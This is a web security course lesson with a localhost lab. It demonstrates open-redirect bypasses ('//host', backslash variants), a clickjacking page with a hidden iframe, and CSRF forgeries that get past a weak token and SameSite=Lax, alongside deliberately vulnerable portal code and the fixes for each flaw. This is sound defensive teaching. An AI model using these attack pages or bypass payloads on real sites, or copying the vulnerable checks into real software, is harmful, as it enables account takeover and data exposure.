# Lesson 21.14: Redirects, framing and CSRF bypasses

Module 21: Web and API security · about 90 minutes · status: reviewed · facts checked 2026-12-03

## Why this matters

On July 28, 2025, CISA added CVE-2023-2533 to its catalog of vulnerabilities known to be exploited in real attacks. It is a cross-site request forgery flaw in PaperCut NG/MF, print management software, and NVD's description says it could let an attacker alter security settings or execute arbitrary code if the target is an administrator with a current login session, typically by deceiving that administrator into clicking a specially crafted link. NVD scored it 8.8. Nobody broke a password. The administrator's own browser carried their session to a request someone else wrote.

The flaws in this lesson share that shape. None of them injects code into the server. Each one borrows the user's browser and the user's trust: a link that starts on your site and ends on someone else's, a button the user can't see, a request the user didn't mean to send. Northstar's research portal already has an anti-CSRF token and `SameSite` cookies, and the portal's developer thinks that closes the subject. This lesson tests that claim in a real browser, finds three ways around it, and fixes each one.

## Before you start

- Recall origins, same-site versus same-origin, and the lab's headless Firefox from [The browser security model](21-01_browser-security.md) (Lesson 21.1): two ports on `127.0.0.1` are different origins but the same site.
- Recall the anti-CSRF token and the `SameSite` cookie attribute from [CSRF and SSRF](21-05_csrf-and-ssrf.md) (Lesson 21.5).
- Recall security headers, including `frame-ancestors`, and the ModSecurity firewall with the Core Rule Set from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9).
- A terminal: WSL2 Ubuntu 24.04 (or an Ubuntu 24.04 VM) as an ordinary user, with Python 3 and curl, and Firefox ESR, geckodriver and Selenium in `~/m21-venv` from [The browser security model](21-01_browser-security.md) (Lesson 21.1). Nothing new is installed. Check them with the block below; if a command reports `not found` or `No module named`, run the install blocks in [The browser security model](21-01_browser-security.md) (Lesson 21.1) first.

**Linux**

```bash
# Print the Firefox ESR, geckodriver and Selenium versions this lesson drives
firefox-esr --version; ~/m21-venv/bin/geckodriver --version | head -1; ~/m21-venv/bin/python3 -c "import selenium; print('Selenium', selenium.__version__)"
```

```text
Mozilla Firefox 153.6.0esr
geckodriver 0.37.1 (300705c65d1b 2026-07-17 09:25 +0000)
Selenium 4.52.0
```

- For the firewall example only: ModSecurity and the Core Rule Set from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9). Without them, skip that one block.

The course ran every block on December 3, 2026 in WSL2 Ubuntu 24.04 with Python 3.12.3, curl 8.5.0 and the versions above. Times, tokens and session IDs differ on every run. The users, records and pages are made up. Every service listens on `127.0.0.1` only and stops at the end of its block; the "attacker" pages are lab pages on your own machine.

You read Python in this lesson. [Reading Python and Bash scripts](../03_Linux_fundamentals/03-09_reading-python-and-bash-scripts.md) (Lesson 3.9) shows how.

## What you'll be able to do

- Find an open redirect, get past two common checks on it, and fix it with a check that parses the URL.
- Build a clickjacking page in the lab, show a real click landing through it, and stop it with `frame-ancestors`.
- Get past an anti-CSRF token and `SameSite=Lax` in three ways, and fix all three, using fetch metadata as a further check.
- Say which of these attacks a web application firewall can see, and what the application's own log shows for each.

## Open redirects and the checks that miss

### The problem

The portal's sign-in link carries the page to return to: `/login?next=/datasets` signs Dana (`dana`) in and sends her to `/datasets`. The developer knows that a `next` value pointing at another site would be a gift to phishers, so the portal accepts only values that start with `/`. Maya Patel (`mpatel`) asks whether that check is enough, and how you would know if someone were using the link against your users.

### A trusted link that ends somewhere else

An **open redirect** is a flaw where an application sends the browser to a destination taken from a request without checking that the destination is one the application intends. MITRE files it as CWE-601, URL Redirection to Untrusted Site. On its own it changes no data on the server. Its value to an attacker is the first half of the link: an email that says "sign in at `127.0.0.1:21141`" points at the real portal, and the user, a mail filter or a browser warning sees a trusted name. OWASP's cheat sheet on redirects notes exactly this: the phishing link looks more trustworthy because the server name is the original site's. The landing page then asks for a password.

The checks that fail are the ones that compare text. "Starts with `/`" sounds like "stays on this site", but the browser reads URLs by its own rules. A value that starts with `//` is a scheme-relative URL: it means "the same scheme, and this host". And for `http` and `https` URLs, the URL Standard treats a backslash as a slash, recording it only as a validation error named `invalid-reverse-solidus`. So `/\host` also starts with `/` and also names another host.

### Worked example: four next values

The block makes the lab folder and writes five files. `portal_app.py` is the portal, in a mode named on its command line: `found` (the developer's "starts with `/`" check), `prefix` (a different check, for Try it) or `fixed`. `pages.py` serves the other pages: port 21148 stands for a team wiki on the same site as the portal, and port 21149, opened as `localhost:21149`, stands for an attacker's site. Because `localhost` and `127.0.0.1` are different hosts, the browser treats `localhost:21149` as a different site from the portal. `browse.py` drives headless Firefox through one scenario with a fresh profile, and `portlog.py` prints the portal's log, one request per line.

Read `safe_next` and `token_ok` in `portal_app.py` before you run anything: they hold this lesson's flaws and fixes. The `redirect` scenario signs Dana in with each `next` value and prints where the tab ended up.

**Linux**

```bash
# Make the lab folder and move into it
mkdir -p ~/m21lab/redirect && cd ~/m21lab/redirect
# Write portal_app.py: the portal in found, prefix or fixed mode, logging every request as one JSON line
cat > portal_app.py <<'PY'
"""Teaching lab: a research portal with a sign-in redirect, a share button and an email setting.
Made-up users and records. Binds to 127.0.0.1 only. Usage: python3 portal_app.py found|prefix|fixed PORT"""
import hashlib, hmac, html, json, secrets, sys, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

MODE, PORT = sys.argv[1], int(sys.argv[2])
SELF = 'http://127.0.0.1:%d' % PORT
KEY = secrets.token_bytes(32)                # signs the fixed portal's tokens
SESSIONS = {}                                 # session ID -> user
EMAIL = {'dana': 'dana@lab.test', 'jdoe': 'jdoe@lab.test'}
SHARED = {'record 7': 'private'}
ISSUED = set()                                # the found portal's tokens, not tied to anyone
LOG = open('%s-portal.log' % MODE, 'a')


def safe_next(target):
    if MODE == 'found':                       # "relative paths only"
        return target if target.startswith('/') else '/home'
    if MODE == 'prefix':                      # "our own site only"
        return target if target.startswith(SELF) else '/home'
    parts = urlsplit(target)                  # fixed: a local path and nothing else
    if parts.scheme or parts.netloc or not target.startswith('/') or target.startswith('//') or '\\' in target:
        return '/home'
    return target


def token_for(sid):
    if MODE == 'fixed':
        return hmac.new(KEY, sid.encode(), hashlib.sha256).hexdigest()[:32]
    t = secrets.token_hex(16)
    ISSUED.add(t)
    return t


def token_ok(sid, form):
    if MODE == 'fixed':
        sent = form.get('token', '')
        return bool(sent) and hmac.compare_digest(sent, token_for(sid))
    if 'token' in form:                        # found: checked only when present, and only against the issued list
        return form['token'] in ISSUED
    return True


class Portal(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def reply(self, code, body='', headers=(), note=''):
        self.send_response(code)
        for k, v in headers:
            self.send_header(k, v)
        if body:
            self.send_header('Content-Type', 'text/html')
            if MODE == 'fixed':
                self.send_header('Content-Security-Policy', "frame-ancestors 'none'")
                self.send_header('X-Frame-Options', 'DENY')
        self.end_headers()
        self.wfile.write(body.encode())
        h = self.headers
        LOG.write(json.dumps({'time': time.strftime('%H:%M:%S'), 'method': self.command, 'path': self.path[:90],
                              'user': self.user, 'status': code, 'origin': h.get('Origin'),
                              'fetch_site': h.get('Sec-Fetch-Site'), 'fetch_dest': h.get('Sec-Fetch-Dest'),
                              'note': note}) + '\n')
        LOG.flush()

    def session(self):
        for part in (self.headers.get('Cookie') or '').split(';'):
            name, _, value = part.strip().partition('=')
            if name == 'session' and value in SESSIONS:
                return value
        return None

    def cross_site_refused(self):
        if MODE != 'fixed':
            return False
        site, origin = self.headers.get('Sec-Fetch-Site'), self.headers.get('Origin')
        if site:
            return site not in ('same-origin', 'none')
        return origin is not None and origin != SELF

    def handle_request(self, form):
        url = urlsplit(self.path)
        q = {k: v[0] for k, v in parse_qs(url.query).items()}
        sid = self.session()
        self.user = SESSIONS.get(sid)
        if url.path == '/login':
            new = secrets.token_hex(16)
            SESSIONS[new] = q.get('user', 'dana')
            self.user = SESSIONS[new]
            go = safe_next(q.get('next', '/home'))
            return self.reply(302, headers=[('Set-Cookie', 'session=%s; Path=/; HttpOnly; SameSite=Lax' % new),
                                            ('Location', go)], note='redirect to ' + go)
        if url.path == '/home':
            if not self.user:
                return self.reply(200, '<p id="r">not signed in</p>')
            return self.reply(200, '<p id="r">signed in as %s | email %s | record 7 %s</p>'
                              % (self.user, html.escape(EMAIL[self.user]), SHARED['record 7']))
        if not self.user:
            return self.reply(403, '<p id="r">sign in first</p>', note='no session')
        if url.path == '/share' and self.command == 'GET':
            return self.reply(200, '<p>Record 7: share with a public link?</p><form method="POST" action="/share">'
                              '<input type="hidden" name="token" value="%s">'
                              '<button id="b" style="position:absolute;left:40px;top:60px;width:160px;height:40px">'
                              'Share record 7</button></form>' % token_for(sid))
        if url.path == '/settings' and self.command == 'GET':
            return self.reply(200, '<form method="POST" action="/settings/email"><input name="email">'
                              '<input type="hidden" name="token" id="t" value="%s"><button>Save</button></form>' % token_for(sid))
        if url.path == '/share' or url.path == '/settings/email':
            if MODE == 'fixed' and self.command != 'POST':
                return self.reply(405, '<p id="r">use POST</p>', note='refused: GET')
            if self.cross_site_refused():
                return self.reply(403, '<p id="r">cross-site request refused</p>', note='refused: fetch metadata')
            data = form if self.command == 'POST' else q
            if not token_ok(sid, data):
                return self.reply(403, '<p id="r">bad token</p>', note='refused: token')
            if url.path == '/share':
                SHARED['record 7'] = 'PUBLIC'
                return self.reply(200, '<p id="r">record 7 is now public</p>', note='SHARED record 7')
            EMAIL[self.user] = data.get('email', '')
            return self.reply(200, '<p id="r">email saved</p>', note='EMAIL now ' + EMAIL[self.user])
        return self.reply(404, '<p>not found</p>')

    def do_GET(self):
        self.handle_request({})

    def do_POST(self):
        body = self.rfile.read(int(self.headers.get('Content-Length') or 0)).decode()
        self.handle_request({k: v[0] for k, v in parse_qs(body).items()})


ThreadingHTTPServer(('127.0.0.1', PORT), Portal).serve_forever()
PY
# Write pages.py: the same-site wiki on 21148 and the attacker's pages on 21149
cat > pages.py <<'PY'
"""Teaching lab: the other pages. Port 21148 stands for a team wiki on the same site as the portal (127.0.0.1);
port 21149, opened as localhost:21149, stands for an attacker's site. Made-up content, 127.0.0.1 only.
Usage: python3 pages.py PORTAL_URL"""
import http.cookiejar, re, sys, threading, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

PORTAL = sys.argv[1]


def jdoe_token():
    """Sign in to the portal as jdoe, the attacker's own account, and copy the token from his settings form."""
    jar = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()),
                                      urllib.request.ProxyHandler({}))
    page = jar.open(PORTAL + '/login?user=jdoe&next=/settings').read().decode()
    return re.search(r'name="token" id="t" value="([0-9a-f]+)"', page).group(1)


DECOY = ('<style>#d{position:absolute;left:40px;top:60px;width:160px;height:40px}'
         'iframe{position:absolute;left:0;top:0;width:400px;height:200px;border:0;opacity:0.0001;z-index:2}</style>'
         '<h3>Spin to win</h3><button id="d">Claim your prize</button><iframe id="f" src="%s/share"></iframe>')
FORM = ('<form id="f" method="POST" action="%s/settings/email"><input name="email" value="%s">%s</form>'
        '<script>document.getElementById("f").submit()</script>')


class Pages(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def do_GET(self):
        url = urlsplit(self.path)
        kind = parse_qs(url.query).get('kind', [''])[0]
        if url.path == '/landing':
            body = '<p id="r">attacker landing page: "Your session expired, enter your password"</p>'
        elif url.path == '/clickjack':
            body = DECOY % PORTAL
        elif kind == 'get':            # a link or script that navigates the whole tab
            body = '<script>location = "%s/settings/email?email=get@evil.example"</script>' % PORTAL
        elif kind == 'no-token':
            body = FORM % (PORTAL, 'notoken@evil.example', '')
        elif kind == 'jdoe-token':
            body = FORM % (PORTAL, 'jdoetoken@evil.example', '<input name="token" value="%s">' % jdoe_token())
        else:
            body = '<p>wiki</p>'
        self.send_response(200)
        self.send_header('Content-Type', 'text/html')
        self.end_headers()
        self.wfile.write(body.encode())


for port in (21148, 21149):
    server = ThreadingHTTPServer(('127.0.0.1', port), Pages)
    threading.Thread(target=server.serve_forever, daemon=True).start()
threading.Event().wait()
PY
# Write browse.py: one headless Firefox scenario per run, each with a fresh profile
cat > browse.py <<'PY'
"""Teaching lab: drive a real headless Firefox through one scenario, with a fresh profile each run.
Usage: browse.py redirect PORTAL NEXT...        sign in with each next= value and print where the tab ends up
       browse.py clickjack PORTAL PAGE          sign in as dana, open PAGE, click its decoy button, print the result
       browse.py forge PORTAL PAGE              sign in as dana, open PAGE (it sends a request), print dana's home"""
import os, shutil, sys, time
from urllib.parse import quote
try:
    from selenium import webdriver
    from selenium.webdriver.common.action_chains import ActionChains
    from selenium.webdriver.firefox.service import Service
except ImportError:
    sys.exit('Selenium not found: run this with ~/m21-venv/bin/python3 (see Lesson 21.1)')
FIREFOX = os.environ.get('FIREFOX') or shutil.which('firefox-esr') or '/usr/bin/firefox-esr'
GECKO = (os.environ.get('GECKODRIVER') or shutil.which('geckodriver')
         or os.path.join(os.path.dirname(sys.executable), 'geckodriver'))
job, portal = sys.argv[1], sys.argv[2]
opts = webdriver.FirefoxOptions()
opts.add_argument('-headless')
opts.binary_location = FIREFOX
b = webdriver.Firefox(options=opts, service=Service(GECKO, log_output='/dev/null'))
b.set_page_load_timeout(15)


def text():
    try:
        return b.find_element('id', 'r').text
    except Exception:
        return b.find_element('tag name', 'body').text.splitlines()[0][:60]


try:
    if job == 'redirect':
        for target in sys.argv[3:]:
            b.get(portal + '/login?user=dana&next=' + quote(target, safe=''))
            time.sleep(0.5)
            print('next=%-38s -> %s' % (target, b.current_url))
    else:
        b.get(portal + '/login?user=dana&next=/home')
        page = sys.argv[3]
        b.get(page)
        time.sleep(1.5)
        if job == 'clickjack':
            b.switch_to.frame(b.find_element('id', 'f'))
            print('the hidden frame shows: ' + text())
            b.switch_to.default_content()
            ActionChains(b).move_to_element(b.find_element('id', 'd')).click().perform()
            time.sleep(1.5)
        b.get(portal + '/home')
        print('%-48s then dana\'s home says: %s' % (page.split('//')[1], text()))
finally:
    b.quit()
PY
# Write portlog.py: print the portal log one request per line
cat > portlog.py <<'PY'
"""Print a portal log one request per line (teaching tool). Usage: python3 portlog.py LOG [WORD]
With WORD, print only lines whose path contains it."""
import json, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    if len(sys.argv) > 2 and sys.argv[2] not in e['path']:
        continue
    print('%-4s %-46s %-5s %s  site=%s dest=%s origin=%s  %s' % (
        e['method'], e['path'][:46], e['user'] or '-', e['status'], e['fetch_site'] or '-', e['fetch_dest'] or '-',
        e['origin'] or '-', e['note']))
PY
# Write lab.sh: wait_port, call, and B, which runs browse.py with the venv's Python
cat > lab.sh <<'SH'
# Helpers for this lesson: everything on 127.0.0.1.
wait_port() { for i in $(seq 50); do (echo > /dev/tcp/127.0.0.1/$1) 2>/dev/null && return; sleep 0.2; done; echo "port $1 not ready"; }
call() { curl --noproxy '*' -s -m 20 "$@"; }
B="$HOME/m21-venv/bin/python3 browse.py"
SH
# Load the helpers
. ./lab.sh
# Start the found portal on 21141 in the background
python3 portal_app.py found 21141 & APP=$!
# Start the other pages in the background
python3 pages.py http://127.0.0.1:21141 & PAGES=$!
# Wait until all three ports answer
wait_port 21141; wait_port 21148; wait_port 21149
# Sign dana in with four next values and print where Firefox ended up each time
$B redirect http://127.0.0.1:21141 /datasets http://localhost:21149/landing //localhost:21149/landing '/\localhost:21149/landing'
# Stop the portal and the pages, and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
# Show the portal's log lines for the sign-in route
python3 portlog.py found-portal.log /login
```

```text
next=/datasets                              -> http://127.0.0.1:21141/datasets
next=http://localhost:21149/landing         -> http://127.0.0.1:21141/home
next=//localhost:21149/landing              -> http://localhost:21149/landing
next=/\localhost:21149/landing              -> http://localhost:21149/landing
GET  /login?user=dana&next=%2Fdatasets              dana  302  site=none dest=document origin=-  redirect to /datasets
GET  /login?user=dana&next=http%3A%2F%2Flocalhost%3 dana  302  site=none dest=document origin=-  redirect to /home
GET  /login?user=dana&next=%2F%2Flocalhost%3A21149% dana  302  site=none dest=document origin=-  redirect to //localhost:21149/landing
GET  /login?user=dana&next=%2F%5Clocalhost%3A21149% dana  302  site=none dest=document origin=-  redirect to /\localhost:21149/landing
```

The check did one thing right: the full URL `http://localhost:21149/landing` was refused and replaced by `/home`. The two values that start with `/` went straight to the attacker's landing page, with Dana still signed in, from a link that began with the portal's address. (`/datasets` doesn't exist in the lab portal; the point is only that it stayed on the portal.)

The log is where a defender sees it. Every line records the `next` value and where the portal sent the user. A `next` that names a host, `//`, or a backslash is never legitimate here, and the portal's own log is the only place that request shows up before the user reaches the other site.

### Worked example: the fix, retested

`safe_next` in `fixed` mode doesn't look at the text first. It hands the value to Python's `urlsplit`, which splits a URL into its scheme, host, path and the rest, and accepts only a value with no scheme, no host, a leading `/`, no `//` and no backslash anywhere. Anything else becomes `/home`. The extra tests are deliberate: Python's documentation warns that `urlsplit` doesn't validate its input and doesn't follow the URL Standard, so the check doesn't trust the split alone to see a host the way a browser would. OWASP's advice goes one better where it can: avoid taking the destination from the user at all, or map a short name to a fixed destination on the server. A sign-in return path is the common case where a local-path check like this one is needed.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/redirect && . ./lab.sh
# Start the fixed portal on 21142 and the other pages in the background
python3 portal_app.py fixed 21142 & APP=$!; python3 pages.py http://127.0.0.1:21142 & PAGES=$!
# Wait until the portal and the attacker's port answer
wait_port 21142; wait_port 21149
# Send the same four next values to the fixed portal
$B redirect http://127.0.0.1:21142 /datasets http://localhost:21149/landing //localhost:21149/landing '/\localhost:21149/landing'
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
```

```text
next=/datasets                              -> http://127.0.0.1:21142/datasets
next=http://localhost:21149/landing         -> http://127.0.0.1:21142/home
next=//localhost:21149/landing              -> http://127.0.0.1:21142/home
next=/\localhost:21149/landing              -> http://127.0.0.1:21142/home
```

The local path survived and all three ways out ended at `/home`. That is the retest: the same four values, flawed build and fixed build, in a real browser.

### Check your understanding

1. The found portal refused `http://localhost:21149/landing` but not `//localhost:21149/landing`. Why does the second one leave the site?
2. An open redirect changes no data on the server. What does an attacker gain from it?
3. Why does the fixed check parse the value with `urlsplit` instead of looking for `http`?

## Clickjacking and framing defenses

### The problem

The portal's share page has one button, "Share record 7", and the request it sends carries an anti-CSRF token from the page itself. The developer's view: another site can't read the token, so it can't forge the share. That's true, and it misses a simpler attack. The other site doesn't have to forge the request if it can get Dana to press the real button.

### A button the user can't see

**Clickjacking** is an attack where a page loads another site's page in a frame, hides or disguises it, and lines up something the user will click with a button in the hidden page, so the user's click lands on the framed site. MITRE calls it Improper Restriction of Rendered UI Layers or Frames (CWE-1021), with UI redress as another name. The framed page is the real page in the real session, so the click sends a genuine same-origin request with a valid token. Nothing about the request is forged.

The defense is a header that tells the browser who may frame the page. `Content-Security-Policy: frame-ancestors 'none'` means nobody may; `'self'` means only the page's own origin. MDN describes the older `X-Frame-Options: DENY` as similar to `'none'` and still supported in older browsers, and both headers work only as HTTP headers: a `<meta>` tag version is ignored. OWASP's clickjacking cheat sheet recommends `frame-ancestors` and adds `SameSite` cookies as another layer, because a `Lax` or `Strict` cookie is withheld from a cross-site frame. It also notes the limit of that layer: it does nothing for a page on the same site, or for an action that needs no sign-in.

### Worked example: the hidden share button

`pages.py` serves a "Spin to win" page with a "Claim your prize" button. On top of it sits the portal's share page in a frame at `opacity:0.0001`, positioned so that the frame's real button covers the decoy exactly. The `clickjack` scenario signs Dana in, opens the page, prints what the invisible frame shows, moves the mouse to the decoy and clicks, then opens Dana's home page. It runs twice: from the attacker's site (`localhost:21149`) and from the wiki on the portal's own site (`127.0.0.1:21148`), which stands for any page on the same site that an attacker can write to.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/redirect && . ./lab.sh
# Start a fresh found log, the found portal on 21141 and the other pages, all in the background
rm -f found-portal.log; python3 portal_app.py found 21141 & APP=$!; python3 pages.py http://127.0.0.1:21141 & PAGES=$!
# Wait until the three ports answer
wait_port 21141; wait_port 21148; wait_port 21149
# Click the decoy on the attacker's site, then on the same-site wiki
$B clickjack http://127.0.0.1:21141 http://localhost:21149/clickjack; $B clickjack http://127.0.0.1:21141 http://127.0.0.1:21148/clickjack
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
# Show the portal's log lines for the share route
python3 portlog.py found-portal.log /share
```

```text
the hidden frame shows: sign in first
localhost:21149/clickjack                        then dana's home says: signed in as dana | email dana@lab.test | record 7 private
the hidden frame shows: Record 7: share with a public link?
127.0.0.1:21148/clickjack                        then dana's home says: signed in as dana | email dana@lab.test | record 7 PUBLIC
GET  /share                                         -     403  site=cross-site dest=iframe origin=-  no session
GET  /share                                         dana  200  site=same-site dest=iframe origin=-  
POST /share                                         dana  200  site=same-origin dest=iframe origin=http://127.0.0.1:21141  SHARED record 7
```

From the attacker's site the frame showed `sign in first`. The session cookie is `SameSite=Lax`, so Firefox didn't send it with a frame on another site, and the click landed on a page with no session. From the wiki the frame showed the real share page, and the click made record 7 public.

Read the log from the portal's side. The `POST /share` that made the record public has `site=same-origin`, the portal's own `Origin`, and it passed the token check: it was the real button. The line before it is the clue. The share page was fetched with `dest=iframe` from `site=same-site`, meaning another page on the same site loaded it in a frame. Those two values come from **fetch metadata headers**: `Sec-Fetch-*` request headers that the browser adds to say where a request came from and what it's for. `Sec-Fetch-Site` is `same-origin`, `same-site`, `cross-site` or `none` (the user typed the address or used a bookmark), and `Sec-Fetch-Dest` says what the response will become, such as `document`, `iframe`, `image` or `script`. A page that should never be framed shouldn't see `dest=iframe` at all.

### Worked example: the frame refused

The fixed portal sends both framing headers on every page. The block shows them with `curl`, then repeats the same-site attack.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/redirect && . ./lab.sh
# Start the fixed portal on 21142 and the other pages in the background
python3 portal_app.py fixed 21142 & APP=$!; python3 pages.py http://127.0.0.1:21142 & PAGES=$!
# Wait until the portal and the wiki answer
wait_port 21142; wait_port 21148
# Show the framing headers on the portal's home page (-D - prints the response headers)
call -o /dev/null -D - http://127.0.0.1:21142/home | grep -i -E 'frame'
# Click the decoy on the same-site wiki
$B clickjack http://127.0.0.1:21142 http://127.0.0.1:21148/clickjack
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
# Show the fixed portal's log lines for the share route
python3 portlog.py fixed-portal.log /share
```

```text
Content-Security-Policy: frame-ancestors 'none'
X-Frame-Options: DENY
the hidden frame shows: Firefox Can’t Open This Page
127.0.0.1:21148/clickjack                        then dana's home says: signed in as dana | email dana@lab.test | record 7 private
GET  /share                                         dana  200  site=same-site dest=iframe origin=-  
```

Firefox fetched the share page, saw `frame-ancestors 'none'`, and refused to show it: the frame holds Firefox's own error page, the click hit the decoy, and record 7 stayed private. The portal still logged the `GET` with `dest=iframe`, because the browser has to fetch a page to read its headers. That line is now evidence of an attempt that failed, and worth an alert if it repeats.

### Check your understanding

4. The share request carried a valid anti-CSRF token. Why didn't the token stop clickjacking?
5. Why did the attack fail from `localhost:21149` but work from the wiki on 21148, before any fix?
6. After the fix, the portal still logged a request for the share page. Why, and what does it tell a defender?

## Getting past CSRF defenses

### The problem

[CSRF and SSRF](21-05_csrf-and-ssrf.md) (Lesson 21.5) gave two defenses: a token tied to the session and `SameSite` cookies. The portal has both, on paper. Its email setting takes a token, and its session cookie is `Lax`. A changed email is worth attacking: the next password reset goes to the new address. Maya wants to know whether the portal's version of each defense holds.

### Three gaps in two defenses

Each defense is only as strong as its least careful line of code. Read `token_ok` and the email route in `portal_app.py` and you'll find three gaps.

- **The token is checked only when it's present.** A request without a `token` field skips the check. OWASP's CSRF cheat sheet says the request should be rejected if the token isn't found.
- **The token isn't tied to the session.** The found portal keeps one list of every token it has handed out and accepts any of them. So any signed-in user can attack another. Here the lab plays the attacker with the `jdoe` account (only the account, not Joe): the attacker signs in with it, copies its token and puts it in a forged form for Dana. The cheat sheet's recommended token is bound to the session, and it says signing tokens without that binding gives minimal protection.
- **The route also accepts `GET`.** `SameSite=Lax` lets a cookie travel on a cross-site request only when it's a top-level navigation with a safe method such as `GET`, as MDN's `Set-Cookie` reference puts it. A link that opens `/settings/email?email=...` is exactly that. The cheat sheet's words: if any state-changing operation is reachable by `GET`, `SameSite=Lax` won't stop it.

`pages.py` has one page per gap. Each signs nothing and asks nothing: opening it sends the request. The `forge` scenario signs Dana in, opens one such page, then prints `dana`'s home page.

![Two CSRF defenses and three gaps: the token is checked only when present and isn't tied to the session, and the SameSite=Lax cookie still travels on a cross-site GET navigation because the email route accepts GET. The fixes: reject a missing token, bind it to the session, no state change on GET.](assets/21-14-three-gaps.svg)

### Worked example: three forgeries

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/redirect && . ./lab.sh
# Start a fresh found log, the found portal on 21141 and the other pages, all in the background
rm -f found-portal.log; python3 portal_app.py found 21141 & APP=$!; python3 pages.py http://127.0.0.1:21141 & PAGES=$!
# Wait until the three ports answer
wait_port 21141; wait_port 21148; wait_port 21149
# The attacker's site navigates the tab to the email route with GET
$B forge http://127.0.0.1:21141 'http://localhost:21149/csrf?kind=get'
# The attacker's site posts a form with no token
$B forge http://127.0.0.1:21141 'http://localhost:21149/csrf?kind=no-token'
# The same-site wiki posts a form with no token
$B forge http://127.0.0.1:21141 'http://127.0.0.1:21148/csrf?kind=no-token'
# The same-site wiki posts a form with jdoe's own token
$B forge http://127.0.0.1:21141 'http://127.0.0.1:21148/csrf?kind=jdoe-token'
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
# Keep a copy of this log for Try it Part 2
cp found-portal.log forgeries.log
# Show the portal's log lines for the settings routes
python3 portlog.py found-portal.log /settings
```

```text
localhost:21149/csrf?kind=get                    then dana's home says: signed in as dana | email get@evil.example | record 7 private
localhost:21149/csrf?kind=no-token               then dana's home says: signed in as dana | email get@evil.example | record 7 private
127.0.0.1:21148/csrf?kind=no-token               then dana's home says: signed in as dana | email notoken@evil.example | record 7 private
127.0.0.1:21148/csrf?kind=jdoe-token             then dana's home says: signed in as dana | email jdoetoken@evil.example | record 7 private
GET  /settings/email?email=get@evil.example         dana  200  site=cross-site dest=document origin=-  EMAIL now get@evil.example
POST /settings/email                                -     403  site=cross-site dest=document origin=http://localhost:21149  no session
POST /settings/email                                dana  200  site=same-site dest=document origin=http://127.0.0.1:21148  EMAIL now notoken@evil.example
GET  /login?user=jdoe&next=/settings                jdoe  302  site=- dest=- origin=-  redirect to /settings
GET  /settings                                      jdoe  200  site=- dest=- origin=-  
POST /settings/email                                dana  200  site=same-site dest=document origin=http://127.0.0.1:21148  EMAIL now jdoetoken@evil.example
```

Three of the four forgeries changed Dana's email. The `GET` worked from the attacker's site, because a top-level `GET` carries a `Lax` cookie. The token-less `POST` from the attacker's site failed with `no session`: `Lax` did its job on a cross-site `POST`. From the same-site wiki, `SameSite` wasn't in play at all, and the missing token and `jdoe`'s token both passed.

The two `jdoe` lines are `pages.py` signing in as `jdoe` to copy that account's token, the step an attacker does once with their own account. The log shows the gaps from the inside: a state change by `GET`, and changes whose `site` is `cross-site` or `same-site` with a foreign `Origin`. The real settings form, used by Dana herself, would send `site=same-origin`.

### Worked example: all three closed

The fixed portal closes each gap where it is. The email route takes `POST` only. A token must be present and must equal an HMAC of the session ID under a key only the server holds, so it's different for every session. And before any token check, it uses fetch metadata: a state-changing request whose `Sec-Fetch-Site` isn't `same-origin` or `none` is refused with 403, the response MDN's reference suggests. OWASP's cheat sheet calls `Sec-Fetch-Site` the primary signal for CSRF protection and makes checking the `Origin` header a mandatory fallback, because not every browser sends the fetch metadata headers: `cross_site_refused` does both.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/redirect && . ./lab.sh
# Start the fixed portal on 21142 and the other pages in the background
python3 portal_app.py fixed 21142 & APP=$!; python3 pages.py http://127.0.0.1:21142 & PAGES=$!
# Wait until the three ports answer
wait_port 21142; wait_port 21148; wait_port 21149
# Repeat the four forgeries against the fixed portal, one browser each
for page in 'http://localhost:21149/csrf?kind=get' 'http://localhost:21149/csrf?kind=no-token' 'http://127.0.0.1:21148/csrf?kind=no-token' 'http://127.0.0.1:21148/csrf?kind=jdoe-token'; do $B forge http://127.0.0.1:21142 "$page"; done
# Stop both and wait for them to exit
kill $APP $PAGES; wait 2>/dev/null
# Show the fixed portal's log lines for the email route
python3 portlog.py fixed-portal.log /settings/email
```

```text
localhost:21149/csrf?kind=get                    then dana's home says: signed in as dana | email dana@lab.test | record 7 private
localhost:21149/csrf?kind=no-token               then dana's home says: signed in as dana | email dana@lab.test | record 7 private
127.0.0.1:21148/csrf?kind=no-token               then dana's home says: signed in as dana | email dana@lab.test | record 7 private
127.0.0.1:21148/csrf?kind=jdoe-token             then dana's home says: signed in as dana | email dana@lab.test | record 7 private
GET  /settings/email?email=get@evil.example         dana  405  site=cross-site dest=document origin=-  refused: GET
POST /settings/email                                -     403  site=cross-site dest=document origin=http://localhost:21149  no session
POST /settings/email                                dana  403  site=same-site dest=document origin=http://127.0.0.1:21148  refused: fetch metadata
POST /settings/email                                dana  403  site=same-site dest=document origin=http://127.0.0.1:21148  refused: fetch metadata
```

Dana's email stayed `dana@lab.test` four times. The `GET` got 405, the attacker's `POST` still had no session, and the two same-site posts were refused by fetch metadata before their tokens were even read. With the token now bound to the session, `jdoe`'s token would have failed next anyway. Two layers each stopping the same request is the point of defense in depth.

One caution from the same cheat sheet: cross-site scripting defeats every CSRF defense, because a script running in the portal's own origin sends genuine same-origin requests and can read the real token. These fixes assume the output encoding of [Cross-site scripting](21-04_xss.md) (Lesson 21.4).

### Worked example: what the firewall sees

